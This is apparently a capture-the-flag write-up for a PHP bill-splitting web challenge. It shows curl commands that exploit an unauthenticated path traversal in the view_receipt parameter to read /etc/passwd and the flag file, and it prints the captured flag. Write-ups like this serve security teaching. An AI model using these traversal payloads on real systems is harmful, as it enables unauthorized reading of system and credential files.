## Description
>My friends and I built the BillSplitter Lite app to track our expenses and settle debts. It uses some extremely advanced math to make sure everyone pays exactly what they owe... Can you find the hidden administrative fee?

>52.59.124.14:5069
---

## Reconnaissance

PHP 8.0 BillSplitter app with two main functions:

- **POST** to create transaction records (stored as files)
- **GET** `?view_receipt=<name>` to read receipt files

Testing reveals unfiltered path traversal in `view_receipt` parameter - **no session required**:

```bash
curl -s "<http://52.59.124.14:5069/?view_receipt=../../../../../etc/passwd>"
# Returns /etc/passwd contents
```

## Exploitation

Direct path traversal to read the flag (no session needed):

```bash
curl -s "<http://52.59.124.14:5069/?view_receipt=../../../../../flag.txt>"
```

![alt text](image.png)

`ENO{wh0_d035nt_l0v3_4_g00d_p4th_tr4v3rs4l}`